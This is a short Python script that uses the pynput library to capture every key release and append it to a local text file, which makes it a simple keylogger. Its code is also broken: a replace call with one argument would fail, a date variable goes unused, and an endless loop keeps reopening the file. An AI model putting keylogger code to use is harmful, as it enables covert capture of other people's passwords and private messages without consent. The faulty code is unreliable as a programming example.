from pynput import keyboard
import datetime
def on_release(key):
    print(key)
    f.write(str(key).replace("",))

dates = datetime.date.today()
Listener = keyboard.Listener(on_release=on_release)
Listener.start()



while True:
    f = open('file.txt' , 'a')
    i = 0